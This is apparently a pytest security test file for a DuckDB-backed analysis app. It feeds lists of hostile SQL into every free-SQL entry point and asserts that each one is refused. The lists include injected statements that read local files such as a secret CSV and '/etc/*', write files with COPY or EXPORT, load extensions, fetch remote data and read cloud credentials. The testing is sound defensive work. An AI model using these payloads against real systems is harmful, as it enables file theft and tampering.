"""QA: SQL typed by hand cannot read or write a file of this computer or reach the network.

Every place that takes free SQL is attacked over HTTP, the way a browser would: the SQL table, its
preview, the SQL console, formulas, update values, and {"sql": ...} conditions in steps, in the
rows / values / profile / aggregates reads, in Explore and in a chart. Each attempt must be
answered with a plain refusal, must not show the secret, must not create a file and must leave
the case as it was.

Holes found by this file and closed in `sqlutil._collect_reads`:
  - a recursive WITH part named like a file whose first half reads "itself" - there the name is
    still the file, not the part (`test_the_first_half_of_a_recursive_part_reads_the_file_not_itself`).
"""

from __future__ import annotations

import json
from pathlib import Path

import duckdb
import pytest

from app import cases
from app import sqlutil as u
from app.errors import UserError
from tests.helpers import add_table

SECRET = "hunter2"


@pytest.fixture
def secret(tmp_path) -> str:
    path = tmp_path / "secret.csv"
    path.write_text(f"id,password\n1,{SECRET}\n")
    return str(path)


@pytest.fixture
def canary(tmp_path) -> Path:
    return tmp_path / "written-by-sql"


@pytest.fixture
def base(client) -> str:
    cid = client.post("/api/cases", json={"name": "Attack"}).json()["case"]["id"]
    rows = [["S1", "Kestrel", "5"], ["S2", "Osprey", "1"], ["S3", "Kestrel", "3"]]
    add_table(cases.get(cid), "shipments", ["id", "carrier", "units"], rows, types={"units": "int"})
    return f"/api/cases/{cid}"


# Expressions: each stands where a formula, a new value or a condition is expected.
EXPRESSIONS = [
    "(select max(password) from read_csv('{secret}'))",
    "(select max(password) from read_csv_auto('{secret}'))",
    "(select max(content) from read_text('{secret}'))",
    "(select max(CAST(content AS VARCHAR)) from read_blob('{secret}'))",
    "(select max(file) from glob('{secret}'))",
    "(select max(Delimiter) from sniff_csv('{secret}'))",
    "(select max(password) from '{secret}')",
    '(select max(password) from "{secret}")',
    "(from '{secret}' select max(password))",
    "(with q as (from read_csv('{secret}')) select max(password) from q)",
    '(with recursive "{secret}"(a, b) as (select * from "{secret}" union all select * from "{secret}" where false) select max(b) from "{secret}")',
    "(select max(b) from (with recursive r(a, b) as (select * from '{secret}' union all select * from r where false) select * from r))",
    "list_transform([1], x -> (select max(password) from read_csv('{secret}')))[1]",
    "list_filter(['a'], x -> exists (select 1 from read_text('{secret}')))[1]",
    "CASE WHEN units > 0 THEN (select max(password) from read_csv('{secret}')) END",
    "(select max(password) from range(1), lateral (select * from read_csv('{secret}')))",
    "(select count(*) from read_parquet('https://example.com/x.parquet'))",
    "(select count(*) from 'https://example.com/x.csv')",
    "(select count(*) from read_json('s3://bucket/x.json'))",
    "(select count(*) from duckdb_extensions())",
    "(select count(*) from duckdb_settings())",
    "(select count(*) from pragma_database_list())",
    "(select count(*) from pragma_table_info('shipments'))",
    "(select count(*) from query('select * from read_csv(''{secret}'')'))",
    "(select count(*) from query_table('shipments'))",
    "(select count(*) from information_schema.tables)",
    "(select count(*) from (show tables))",
    "1); COPY (select 1) TO '{canary}'; SELECT (1",
    "1) FROM read_csv('{secret}') --",
    "1; COPY shipments TO '{canary}'",
    "1); ATTACH '{canary}' AS x; SELECT (1",
    "1); INSTALL httpfs; LOAD httpfs; SELECT (1",
    "1); PRAGMA enable_profiling; SELECT (1",
    "1); SET enable_external_access = true; SELECT (1",
    "1); EXPORT DATABASE '{canary}'; SELECT (1",
]

# Whole statements: each stands where a query is expected.
QUERIES = [
    "select * from read_csv('{secret}')",
    "select * from '{secret}'",
    'select * from "{secret}"',
    "from '{secret}'",
    "table '{secret}'",
    "describe '{secret}'",
    "summarize '{secret}'",
    "select * from shipments s asof join '{secret}' h on true",
    "select * from shipments union all by name select * from read_csv('{secret}')",
    "select content from read_text('{secret}')",
    "select * from glob('/etc/*')",
    "select * from shipments where id in (from read_text('{secret}') select content)",
    'with recursive "{secret}"(a, b) as (select * from "{secret}" union all select * from "{secret}" where false) select * from "{secret}"',
    'with recursive "{secret}"(a, b) as (select * from "{secret}" union select * from "{secret}" where false) select * from "{secret}"',
    'select * from (with "{secret}" as (select 1) select 1) a, "{secret}"',
    'with x as (select 1 as n) select (with "{secret}" as (select 9) select 1), password from "{secret}"',
    "select list_transform([1], x -> (select max(password) from read_csv('{secret}')))",
    "unpivot read_csv('{secret}') on id, password",
    "pivot read_csv('{secret}') on id using max(password)",
    "select * from read_parquet('https://example.com/x.parquet')",
    "select * from 'https://example.com/x.csv'",
    "select * from 's3://bucket/x.parquet'",
    "select * from duckdb_extensions()",
    "select * from pragma_database_list()",
    "select * from information_schema.tables",
    "select * from pg_catalog.pg_tables",
    "select * from sqlite_master",
    "select * from duckdb_tables",
    "show tables",
    "copy (select 1) to '{canary}'",
    "copy shipments to '{canary}' (format csv)",
    "copy shipments from '{secret}'",
    "select 1; copy (select 1) to '{canary}'",
    "attach '{canary}' as x",
    "attach '{secret}' as x (type csv)",
    "install httpfs",
    "load httpfs",
    "force install httpfs from 'http://example.com'",
    "export database '{canary}'",
    "import database '{canary}'",
    "pragma database_list",
    "pragma enable_profiling",
    "set enable_external_access = true",
    "set temp_directory = '{canary}'",
    "reset memory_limit",
    "call pragma_version()",
    "call load_aws_credentials()",
    "create table t as select * from read_csv('{secret}')",
    "create view v as select * from read_csv('{secret}')",
    "create macro m() as table select * from read_csv('{secret}')",
    "create secret s (type s3)",
    "insert into shipments select * from shipments",
    "update shipments set units = 0",
    "delete from shipments",
    "drop table shipments",
    "explain analyze select * from read_csv('{secret}')",
    "prepare p as select * from read_csv('{secret}')",
    "checkpoint",
    "vacuum",
    "use memory",
    "begin transaction",
]


def _fill(text: str, secret: str, canary: Path) -> str:
    return text.replace("{secret}", secret).replace("{canary}", str(canary))


def _refused(answer) -> None:
    assert answer.status_code == 400, (answer.status_code, answer.text[:300])
    error = answer.json()["error"]
    assert error["code"] == "bad_request" and error["message"]
    assert SECRET not in answer.text


def test_duckdb_itself_would_read_the_secret(secret):
    # the attack is real: without the check DuckDB reads the file both ways
    con = duckdb.connect()
    assert con.execute(f"select password from read_csv('{secret}')").fetchall() == [(SECRET,)]
    assert con.execute(f"select password from '{secret}'").fetchall() == [(SECRET,)]


def test_the_first_half_of_a_recursive_part_reads_the_file_not_itself(secret):
    name = u.qi(secret)
    query = f"with recursive {name}(a, b) as (select * from {name} union all select * from {name} where false) select * from {name}"
    assert (1, SECRET) in duckdb.connect().execute(query).fetchall()  # DuckDB reads the file in the first half
    assert u.table_names(query) == {secret}  # so the check must count it as a table read
    with pytest.raises(UserError) as caught:
        u.check_expression(f"(select max(b) from ({query}))")
    assert "reads the table" in caught.value.message
    # the half after UNION does read the part itself, and a part defined before is not a table either
    assert u.table_names("with recursive r(n) as (select 1 union all select n + 1 from r where n < 3) select * from r") == set()
    assert u.table_names("with recursive a as (select 1), r(n) as (select * from a union all select n from r where false) select * from r") == set()
    assert u.table_names("with recursive r(n) as (select * from r union all select 1) select * from r") == {"r"}


def test_a_recursive_query_over_its_own_rows_still_works(client, base):
    query = "with recursive r(n) as (select 1 union all select n + 1 from r where n < 4) select n, n * n as sq from r"
    answer = client.post(f"{base}/sql", json={"sql": query})
    assert answer.status_code == 200 and [row[1:] for row in answer.json()["rows"]] == [[1, 1], [2, 4], [3, 9], [4, 16]]
    formula = {"op": "formula", "params": {"name": "steps", "expr": "(with recursive r(n) as (select 1 union all select n + 1 from r where n < units) select count(*) from r)"}}
    assert client.post(f"{base}/nodes/n1/steps", json=formula).status_code == 200
    rows = client.get(f"{base}/nodes/n1/rows").json()
    at = [column["name"] for column in rows["columns"]].index("steps") + 1
    assert [row[at] for row in rows["rows"]] == [5, 1, 3]


@pytest.mark.parametrize("query", QUERIES)
def test_no_query_reads_or_writes_outside_the_case(client, base, secret, canary, query):
    query = _fill(query, secret, canary)
    before = client.get(f"{base}/state").json()
    _refused(client.post(f"{base}/sql", json={"sql": query}))
    _refused(client.post(f"{base}/nodes", json={"kind": "sql", "inputs": [], "params": {"sql": query}}))
    preview = client.post(f"{base}/nodes/preview", json={"kind": "sql", "inputs": [], "params": {"sql": query}})
    assert SECRET not in preview.text and (preview.status_code == 400 or preview.json().get("ok") is False), preview.text[:300]
    after = client.get(f"{base}/state")
    assert SECRET not in after.text and after.json()["rev"] == before["rev"] and after.json()["recipe"] == before["recipe"]
    assert not canary.exists()


@pytest.mark.parametrize("expr", EXPRESSIONS)
def test_no_expression_reads_or_writes_outside_the_case(client, base, secret, canary, expr):
    expr = _fill(expr, secret, canary)
    before = client.get(f"{base}/state").json()
    condition = {"sql": f"({expr}) IS NOT NULL"}
    steps = [
        {"op": "formula", "params": {"name": "leak", "expr": expr}},
        {"op": "update", "params": {"set": [{"col": "carrier", "expr": f"CAST({expr} AS VARCHAR)"}]}},
        {"op": "update", "params": {"set": [{"col": "carrier", "expr": "'x'"}], "where": condition}},
        {"op": "filter", "params": {"where": condition}},
        {"op": "filter", "params": {"where": {"any": [{"col": "units", "op": ">", "value": 99}, {"not": {"all": [condition]}}]}}},
    ]
    for step in steps:
        _refused(client.post(f"{base}/nodes/n1/steps", json=step))
        preview = client.post(f"{base}/nodes/n1/steps/preview", json=step)
        assert SECRET not in preview.text and (preview.status_code == 400 or preview.json()["ok"] is False), preview.text[:300]
    wanted = json.dumps(condition)
    for path in ("rows", "values", "profile", "aggregates"):
        _refused(client.get(f"{base}/nodes/n1/{path}", params={"filter": wanted, "col": "carrier"}))
    _refused(client.post(f"{base}/nodes/n1/rows", json={"filter": condition}))
    summary = {"kind": "group", "inputs": ["n1"], "params": {"by": ["carrier"], "aggs": [{"agg": "count", "where": condition}]}}
    _refused(client.post(f"{base}/nodes", json=summary))
    count = {"kind": "agg", "agg": "count"}
    _refused(client.post(f"{base}/explore", json={"node": "n1", "measure": count, "scope": condition, "path": []}))
    _refused(client.post(f"{base}/explore", json={"node": "n1", "measure": count, "scope": None, "path": [condition]}))
    _refused(client.post(f"{base}/explore", json={"node": "n1", "measure": {"kind": "share", "where": condition}, "scope": None, "path": []}))
    chart = {"type": "bar", "node": "n1", "x": {"col": "carrier"}, "filter": condition}
    _refused(client.post(f"{base}/charts/data", json={"spec": chart}))
    pinned = client.post(f"{base}/pin", json={"chart": chart, "slide": "tray"})
    assert pinned.status_code == 400 and SECRET not in pinned.text
    after = client.get(f"{base}/state")
    assert SECRET not in after.text and after.json()["rev"] == before["rev"] and after.json()["recipe"] == before["recipe"]
    assert not canary.exists()


def test_every_surface_of_the_attack_answers_an_honest_condition(client, base):
    # the refusals above mean something only if the same requests work with a harmless condition
    condition = {"sql": "units > 2"}
    wanted = json.dumps(condition)
    for path in ("rows", "values", "profile", "aggregates"):
        assert client.get(f"{base}/nodes/n1/{path}", params={"filter": wanted, "col": "carrier"}).status_code == 200, path
    assert client.post(f"{base}/nodes/n1/rows", json={"filter": condition}).json()["matched"] == 2
    count = {"kind": "agg", "agg": "count"}
    for body in (
        {"node": "n1", "measure": count, "scope": condition, "path": []},
        {"node": "n1", "measure": count, "scope": None, "path": [condition]},
        {"node": "n1", "measure": {"kind": "share", "where": condition}, "scope": None, "path": []},
    ):
        answer = client.post(f"{base}/explore", json=body)
        assert answer.status_code == 200, answer.text[:300]
    chart = {"type": "bar", "node": "n1", "x": {"col": "carrier"}, "filter": condition}
    assert client.post(f"{base}/charts/data", json={"spec": chart}).status_code == 200
    assert client.post(f"{base}/pin", json={"chart": chart, "slide": "tray"}).status_code == 200
    summary = {"kind": "group", "inputs": ["n1"], "params": {"by": ["carrier"], "aggs": [{"agg": "count", "where": condition}]}}
    assert client.post(f"{base}/nodes/preview", json=summary).json()["ok"] is True
    for step in (
        {"op": "formula", "params": {"name": "double", "expr": "units * 2"}},
        {"op": "update", "params": {"set": [{"col": "carrier", "expr": "upper(carrier)"}], "where": condition}},
        {"op": "filter", "params": {"where": condition}},
    ):
        assert client.post(f"{base}/nodes/n1/steps/preview", json=step).json()["ok"] is True
    assert client.post(f"{base}/sql", json={"sql": "select carrier, sum(units) as units from shipments group by 1 order by 1"}).json()["rows"] == [
        ["1", "Kestrel", 8],
        ["2", "Osprey", 1],
    ]


def test_a_recipe_tampered_with_on_disk_builds_nothing_from_a_file(client, base, secret):
    # a case imported from someone else, or edited by hand: the check runs again when the table is built
    case = cases.get(base.rsplit("/", 1)[1])
    name = u.qi(secret)
    query = f"with recursive {name}(a, b) as (select * from {name} union all select * from {name} where false) select * from {name}"
    assert client.post(f"{base}/nodes", json={"kind": "sql", "inputs": [], "params": {"sql": "select 1 as n"}}).status_code == 200

    def tamper(recipe: dict) -> None:
        recipe["nodes"]["n2"]["params"]["sql"] = query
        recipe["nodes"]["n1"]["steps"].append({"id": "s99", "op": "formula", "params": {"name": "leak", "expr": f"(select max(b) from ({query}))"}})

    case.commit("Tampered", tamper)
    state = client.get(f"{base}/state?wait=1")
    assert SECRET not in state.text
    assert {state.json()["nodes"][nid]["status"] for nid in ("n1", "n2")} == {"error"}
    for nid in ("n1", "n2"):
        assert SECRET not in client.get(f"{base}/nodes/{nid}/rows").text
